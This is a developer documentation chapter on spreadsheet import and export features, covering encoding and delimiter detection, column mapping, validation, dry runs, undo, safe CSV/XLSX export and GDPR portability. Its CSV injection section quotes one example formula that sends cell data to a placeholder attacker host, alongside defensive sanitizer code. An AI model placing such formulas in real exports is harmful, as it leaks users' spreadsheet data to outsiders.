+++
title = "Imports & Exports"
description = "Spreadsheet import as a product feature: encodings, mapping, row-level errors, dry runs, re-import and undo, plus safe CSV and XLSX exports and portability."
category = "Building Blocks"
part = "Files & Integrations"
order = 460
tags = ["architecture", "imports", "exports", "csv", "xlsx", "gdpr"]
+++

Business applications are adopted through spreadsheets: a new customer starts by uploading contacts, a price list, or a CSV exported in 2019. Eventually they want their data back out, for a report, their accountant, the next system, or because the law says so.

Import looks like parsing but is mostly a product problem. The encoding is undeclared, the delimiter depends on the saving laptop's country, and columns carry the old system's names. Some rows are wrong, some duplicate existing records, and the uploader must see which and fix them without starting over. Export looks trivial but hides a security hole and a support queue of "the zeros disappeared from our ZIP codes."

My rule: **an import is a reviewable, resumable, reversible batch, never a loop of inserts; an export is a safe, typed file that answers to the same permissions as the screen it came from.** The API side (batch endpoints, per-item results) is in [Bulk Operations](/docs/requests/bulk-operations); this chapter is the file-in, file-out feature on top.

## An Import Is a Batch With Stages

Model every import as a record that moves through stages, each visible to the person who started it:

| Stage | What happens | The person sees |
| --- | --- | --- |
| **Uploaded** | The file is stored and checked | File name, size, rows detected |
| **Parsed** | Encoding, delimiter and header row are detected | A preview of the first rows as columns |
| **Mapped** | Columns are matched to fields | The mapping, editable, with unmapped columns listed |
| **Validated** | Every row is checked and matched to existing records | Counts to create, update, skip and fix, with row-level errors |
| **Committed** | Valid rows are written in chunks | Progress, then a final report |
| **Reverted** (optional) | The batch is undone | What was removed and restored |

It's a workflow like any other ([Workflows & State Machines](/docs/building-blocks/workflows#make-the-states-explicit)): an `import_batches` row with a state, the stored file, the mapping, the counts and a history. Nothing before commit touches tenant data, so a person can leave halfway and resume at the mapping screen tomorrow.

## Upload and Parse

The file goes straight to object storage with a scoped credential, checked for size and type before anything opens it ([File Uploads](/docs/building-blocks/file-uploads#keep-bytes-off-the-application)). Parsing then makes three guesses, each shown to the person, not trusted silently.

**Encoding.** The WHATWG Encoding Standard calls UTF-8 "the most appropriate encoding for interchange of Unicode," and its decoder treats a byte order mark as "more authoritative than anything else." So:

1. A BOM decides: UTF-8 (`EF BB BF`) or UTF-16 in either byte order.
2. Otherwise, try strict UTF-8. A file that decodes without one invalid sequence is almost certainly UTF-8.
3. Otherwise, fall back to the tenant locale's legacy encoding, usually windows-1252 in the Americas and Western Europe (the standard treats `latin1` and `iso-8859-1` as windows-1252). The preview shows whether "Müller" survived or became mojibake, with a control to pick another encoding.

Never decode with replacement characters and carry on: a `U+FFFD` in a name is data loss found months later. See [Text & Unicode](/docs/fundamentals/text-and-unicode#utf-8-everywhere).

**Delimiter.** Comma-decimal locales save CSV files with semicolons; other systems use tabs or pipes. Pick the candidate (`,`, `;`, `\t`, `|`) that splits every sampled row into the same number of fields. Python's `csv.Sniffer` does this, calling itself "a rough heuristic" that "may produce both false positives and negatives." Show the result and let the person change it.

**Header row.** Usually the first row; sometimes title lines sit above it, or there's none. Detect it (distinct strings above numbers and dates) and confirm it in the preview.

Use a real CSV parser, never split on commas. RFC 4180 is the closest thing to a standard (it's Informational, and "does not specify an Internet standard of any kind"): fields with commas, double quotes or line breaks are quoted, and inner quotes are doubled. Quoted fields can hold newlines, so file lines and data rows differ; report errors by row and keep the line for support. Go's `encoding/csv` follows RFC 4180, gives each field's line and column via `FieldPos`, and has `LazyQuotes` for malformed quoting.

**Spreadsheets** (XLSX) skip encoding and delimiter guesses but bring their own. Pick the sheet explicitly when there are several. Dates are serial numbers read through the cell's format. Excel keeps 15 digits of precision, so a 16-digit account number arrives missing its last digit, and identifiers typed as numbers have lost leading zeros. Read text cells as text, and warn when an identifier column arrives as numbers.

## Mapping Columns to Fields

Mapping turns the old system's headers into your fields. People repeat it monthly, so make the second time fast.

- **Suggest a mapping** from headers: exact matches on field names and labels, then known aliases ("E-mail," "Email Address," "email" all suggest `email`), then nothing. A wrong guess is worse than an empty one.
- **Every column is mapped or explicitly ignored.** Unmapped required fields block the next stage with a clear message; unmapped columns are listed, not dropped.
- **Custom fields are targets** like built-in ones, validated against their definitions ([Custom Fields](/docs/building-blocks/custom-fields#validating-against-definitions)).
- **Values get mapped too.** "Y," "Yes," "TRUE" and "1" become `true`; the old system's status labels become your option keys; "Residential" becomes `residential`. Show each distinct enumerated value with its mapping, and require a decision for those that don't match.
- **Save the mapping as a template,** named and keyed by its set of headers. Files with those headers get it automatically. Scheduled files from another company need more than a template: [File & Batch Exchange](/docs/building-blocks/file-exchange).

Declare formats where data is ambiguous: is `03/04/2026` the 3rd of April or the 4th of March, is `1.234` one thousand or one point two, what time zone are the times in? Infer from the whole column (`25/04/2026` settles date order), ask when that fails, and store the answer in the template.

## Validation With Row-Level Errors

Rows get the same validation and messages as an API create ([Error Responses](/docs/requests/error-responses)); an import that validates differently is a back door for bad data.

- **Errors are per row and per column,** with the row number in the person's file and the original value: "Row 214, Email: `jane@exmaple` is not a valid email address."
- **Validate the whole file before committing anything,** so the report lists every problem at once, not one error per upload.
- **Give the errors back as a file:** the failed rows with their original columns, plus an `errors` column. The person fixes them in the spreadsheet they have open and uploads just those rows.
- **Warnings aren't errors.** A missing optional phone or a very old date may merit a flag, not a refusal; show warnings separately and let the person proceed.
- **Cap the work, not the person.** Stop collecting errors past a few thousand (the file is probably mapped wrong, and the report should say so), and enforce documented per-plan file and row limits at upload, not at row 900,000.

## Preview and Dry Run

Validation is a dry run: it parses, maps, validates and matches every row against existing records, writes nothing, and reports what commit would do:

> 2,840 rows: **2,511 new** customers, **291 updates** to existing customers, **12 unchanged**, **26 with errors** (download).

Sample each group, especially updates with before and after values: a mis-mapped column overwrites good data on hundreds of records. Commit applies exactly the previewed plan; if the file, mapping or matched records changed since, revalidate rather than commit an unapproved plan.

## Matching, Duplicates and Re-Import

Importing a file twice must not duplicate every record. That needs a **match key**: the fields that identify a row's record.

- **External IDs first.** Map the source system's own IDs into a per-source crosswalk and match on them ([Record Linkage](/docs/building-blocks/record-linkage#crosswalks-of-external-ids)). Next month's export then updates the same records.
- **Natural keys next:** email for people, SKU for products, invoice number for invoices, chosen per record type and shown as "matched on email."
- **Fuzzy matches are suggestions,** not updates. A row resembling a record by name and address goes to review, like any match-before-create ([Record Linkage](/docs/building-blocks/record-linkage#match-before-create)).
- **Duplicates within the file** are caught: a second row with the same match key is an error, or merged by an explicit rule, never a second record.
- **The mode is explicit:** create only, update only, or both. "Create only" is the safe default for a first import; "update only" is how people bulk-edit a field.
- **Blank means "leave alone."** An empty cell in an update doesn't clear the existing value unless the person chose "blank cells clear values" for that import. Otherwise a sparse sheet wipes what it doesn't mention.
- **The same file is recognized.** Hash the file and mapping; an identical pair offers the previous result instead of a second run.

## Partial Failure

When 26 of 2,840 rows have errors, two policies are defensible:

- **Import the valid rows** and report the rest. Best for contacts, products and most reference data, where each row stands alone.
- **All or nothing.** Required when rows depend on each other: invoice lines that must sum to their invoice, a chart of accounts, an opening balance import that must balance.

My default: validate everything, then let the person choose, with "import the valid rows" preselected for independent records and "all or nothing" enforced for dependent ones. It's the independent-versus-atomic split from [Bulk Operations](/docs/requests/bulk-operations#partial-failure), decided per record type, not by a flag nobody notices. Failed rows return as the error file for a smaller second import.

## Undoing an Import

Wrong imports surface an hour later (shifted columns, the wrong file, last year's price list) and must be recoverable.

- **Stamp every row an import writes** with its `import_batch_id`, on created records and in updated ones' history.
- **Keep the before-image of every updated field,** per batch: record, field, old value, new value.
- **Revert is a new operation,** not a hard delete of history: it soft-deletes created records (so references don't dangle) and restores changed values, audited as a revert by the requester ([Audit Trails](/docs/building-blocks/audit-trails#amend-don-t-overwrite)).
- **Don't clobber later work.** A field changed since the import keeps its newer value, and the revert reports it. A created record that has since gained invoices or activity is reported for a decision, not deleted.
- **Undo has a window,** stated on the import screen (a week suits most data), after which before-images are purged on the retention schedule ([Data Retention](/docs/building-blocks/data-retention#retention-windows)).

## Large Files Run in the Background

Past a few thousand rows, an import is a job, never part of the upload request ([Background Jobs](/docs/architecture/background-jobs#when-work-leaves-the-request)). The API answers `202 Accepted` with an operation the client polls ([Long-Running Operations](/docs/requests/long-running-operations#the-operation-resource)), and the import screen shows the same progress.

- **Stream, don't load.** Read row by row; a 200 MB CSV shouldn't need 200 MB of memory, let alone the several times that a parsed object graph takes.
- **Commit in chunks** of a few hundred to a few thousand rows per transaction, with the batch's checkpoint (last committed row) in the same transaction. A crashed worker resumes there; chunks are idempotent because matching reruns on retry.
- **Stage in bulk, then merge.** For very large imports, `COPY` parsed rows into a per-batch staging table, validate and match with set-based SQL, then insert and update from it. Much faster than row-by-row code, but validation then lives in two places, so reserve it for record types that need it.
- **Progress is rows processed out of rows total,** plus counts by outcome. A bare percentage looks stuck at 99%.
- **Cancellation stops at the next chunk boundary,** leaving a batch partly committed and fully revertible.
- **Fair scheduling.** One tenant's two-million-row import shouldn't delay another's 50-row one; queue imports per tenant with a concurrency limit ([Multi-Tenancy](/docs/architecture/multi-tenancy#noisy-neighbors)).
- **Side effects are batched or suppressed.** 3,000 imported customers mustn't trigger 3,000 welcome emails or webhook deliveries one by one. Decide per record type and tell the person ("no notifications will be sent").

## Exports

An export must open correctly in the person's tools and contain exactly what they may see.

**Formats.**

- **CSV per RFC 4180,** with a header row, CRLF line endings, fields quoted when they contain a comma, quote or line break, and the `text/csv` media type (with `header=present`). UTF-8 always. Excel's support page says a UTF-8 CSV opens correctly "if it was saved with BOM," so spreadsheet-bound files start with one; machine-bound files can offer a choice.
- **XLSX** (Office Open XML, ECMA-376) for spreadsheet users with typed data: dates as dates, money as formatted numbers, identifiers as text cells so ZIP codes and account numbers keep leading zeros and digits. A worksheet holds at most 1,048,576 rows and 16,384 columns, and a cell 32,767 characters; a larger export splits into sheets or falls back to CSV, never silently truncates.
- **JSON** (or JSON Lines for large sets) for machines and portability, with the API's field names and shapes ([JSON Field Conventions](/docs/requests/json-conventions)).

**Content.**

- **What's on the screen is what's in the file:** same filters, sort and visible columns, plus a "full export" with every field. Custom fields get a column each, headed by their label ([Custom Fields](/docs/building-blocks/custom-fields#everywhere-a-field-goes)).
- **Values are raw, not formatted.** Amounts as plain decimals with a currency column, never `$1,234.50`; timestamps in ISO 8601 with an offset, time zone stated in the header or file name; enumerations as labels with an option to export keys.
- **Exports round-trip.** An exported file can be edited and reimported with the template matching its headers, its record IDs as the match key: the bulk edit most customers want.
- **Permissions apply at export time,** to rows and columns: a field hidden from a role is absent from its export, and export size is worth logging. Exports are a favorite way for customer lists to walk out, so audit them like reads of sensitive records ([Audit Trails](/docs/building-blocks/audit-trails#log-access-not-just-changes)).

### CSV Injection

Spreadsheets treat a cell starting with `=`, `+`, `-` or `@` as a formula. If exported values came from users (a name, a note, a product title), a value like `=HYPERLINK("https://evil.example/?d="&A2,"Click")` becomes a live formula in your customer's spreadsheet, under your brand. OWASP adds tab, carriage return, line feed and full-width variants some locales treat as formulas.

OWASP's mitigation: quote every field, prefix a single quote to cells starting with a trigger character, and double any quotes inside. It admits nothing works in every spreadsheet application, and Excel can drop the protection after a save and reopen. My default:

- **Neutralize free-text values in CSV exports** with a leading `'` when they start with a trigger character, and leave typed columns (amounts, dates, IDs) alone, since a negative amount legitimately starts with `-`.
- **Prefer XLSX for spreadsheet users,** writing user-supplied values as string cells, which a spreadsheet won't evaluate.
- **Offer a raw CSV for machines,** unmodified and labeled, because the prefix is data corruption to a program.

```go tab="Go"
// SpreadsheetSafe neutralizes a user-supplied text value for a CSV that a
// person will open in a spreadsheet. Apply it to free-text columns only:
// typed columns (amounts, dates) can legitimately start with "-".
func SpreadsheetSafe(value string) string {
	if value == "" {
		return value
	}
	r, _ := utf8.DecodeRuneInString(value)
	switch r {
	case '=', '+', '-', '@', '\t', '\r', '\n', '＝', '＋', '－', '＠':
		return "'" + value
	}
	return value
}
```

```rust tab="Rust"
/// Neutralizes a user-supplied text value for a CSV that a person will open in
/// a spreadsheet. Apply it to free-text columns only: typed columns (amounts,
/// dates) can legitimately start with "-".
pub fn spreadsheet_safe(value: &str) -> Cow<'_, str> {
    match value.chars().next() {
        Some('=' | '+' | '-' | '@' | '\t' | '\r' | '\n' | '＝' | '＋' | '－' | '＠') => {
            Cow::Owned(format!("'{value}"))
        }
        _ => Cow::Borrowed(value),
    }
}
```

The CSV writer still quotes; this only changes what a spreadsheet does with the value inside the quotes.

### Large Exports and Expiring Links

A few hundred rows can stream back in the response. Bigger exports are jobs: the request returns an operation, the job writes to object storage, and the person gets a link when it's ready ([Long-Running Operations](/docs/requests/long-running-operations#webhooks-on-completion)).

- **The link is a short-lived signed URL,** issued by your application after checking session and permission, not a long-lived URL in an email. On S3, a Signature Version 4 presigned URL lasts at most 7 days, and one created with temporary credentials (an IAM role, as most application servers use) expires with them, often within hours. Email your own stable link ("download your export"), which signs a fresh few-minute URL on each click.
- **Export files are retained briefly,** a few days, then deleted by a lifecycle rule. Each is a full copy of customer data outside the database, and one that lingers is a breach waiting for a misconfigured bucket.
- **Exports are snapshots.** Read from a consistent snapshot or replica, and put the as-of time in the file name and notification.

## Exporting for Data Portability

Under GDPR Article 20, a person has the right to receive the personal data they provided "in a structured, commonly used and machine-readable format" and have it transmitted to another controller "where technically feasible". The right applies when processing is based on consent or a contract and "carried out by automated means", and it must not adversely affect others' rights and freedoms. The other data subject rights and their deadlines are in [GDPR](/docs/compliance/gdpr#data-subject-rights).

A portability export reuses the export machinery, with differences:

- **Scope is a person, not a screen:** every record type holding data they provided, collected by subject ID. Keep that list of record types with the retention schedule; erasure uses the same map ([Data Retention](/docs/building-blocks/data-retention#erasure-requests)).
- **Machine-readable means JSON or CSV,** in an archive with one file per record type and a short readme of the fields. A PDF of screenshots isn't portable.
- **Other people's data stays out,** or is reduced to what the person needs: their messages, not the other party's profile.
- **Delivery is to the verified person,** through the same expiring-link flow, after identity checks proportionate to the contents. A portability export sent to the wrong address is the breach.
- **Business customers ask for the same thing** for their whole tenant at contract end. A documented, self-serve full export in open formats makes leaving possible and signing less risky.

## Checklist

- Imports are batches with stages (uploaded, parsed, mapped, validated, committed, reverted) that change nothing until commit.
- Encoding follows the BOM, then strict UTF-8, then a locale fallback shown in a preview; nothing decodes with replacement characters.
- Delimiter and header row are detected, shown and overridable; parsing uses a real RFC 4180 parser.
- Column and value mappings are suggested, editable and saved as templates keyed by headers; ambiguous formats are declared.
- Validation matches the API, covers the whole file, reports per row and column, and returns an error file.
- The dry run reports creates, updates, skips and errors before anything is written, and commit applies exactly that plan.
- Match keys (external IDs, natural keys) make re-imports update instead of duplicate; blank cells leave values alone by default.
- Partial failure policy is per record type; dependent rows import all or nothing.
- Every imported row carries its batch ID, updates keep before-images, and a batch can be reverted within a stated window.
- Large imports stream, commit in checkpointed chunks, report progress, and are scheduled fairly per tenant.
- Exports are RFC 4180 CSV with a BOM for spreadsheets, XLSX with typed and text cells, or JSON; raw values, permissions applied, audited.
- User-supplied text in spreadsheet CSVs is neutralized against formula injection.
- Large exports are jobs with short-lived signed links behind a stable authenticated link, and files expire within days.
- Portability exports cover everything a person provided, in machine-readable formats, delivered only to them.

## References

**Specifications**

- [RFC 4180: Common Format and MIME Type for CSV Files](https://www.rfc-editor.org/rfc/rfc4180), quoting, escaped quotes, CRLF and the `text/csv` type with `charset` and `header` parameters
- [WHATWG Encoding Standard](https://encoding.spec.whatwg.org/), UTF-8 for interchange, BOM sniffing, and `latin1` as a label for windows-1252
- [ECMA-376: Office Open XML File Formats](https://ecma-international.org/publications-and-standards/standards/ecma-376/), the XLSX format, also ISO/IEC 29500
- [GDPR Article 20: Right to data portability](https://gdpr-info.eu/art-20-gdpr/), the structured, machine-readable format and its conditions

**Reference**

- [Go: encoding/csv](https://pkg.go.dev/encoding/csv), RFC 4180 parsing, `LazyQuotes`, `FieldsPerRecord` and `FieldPos` for error positions
- [Python: csv.Sniffer](https://docs.python.org/3/library/csv.html), delimiter and header detection, and its own warning that it's a heuristic
- [Microsoft: Excel specifications and limits](https://support.microsoft.com/en-us/office/excel-specifications-and-limits-1672b34d-7043-467e-8e27-269d656771c3), 1,048,576 rows, 16,384 columns, 32,767 characters per cell and 15-digit precision
- [Microsoft: Opening CSV UTF-8 files correctly in Excel](https://support.microsoft.com/en-us/office/opening-csv-utf-8-files-correctly-in-excel-8a935af5-3416-4edd-ba7e-3dfd2bc4a032), why exports for spreadsheets carry a BOM
- [AWS: Download and upload objects with presigned URLs](https://docs.aws.amazon.com/AmazonS3/latest/userguide/using-presigned-url.html), the 7-day maximum and expiry with temporary credentials

**In practice**

- [OWASP: CSV Injection](https://community.owasp.org/attacks/CSV_Injection), the trigger characters, the quoting and single-quote mitigation, and why no single technique is reliable
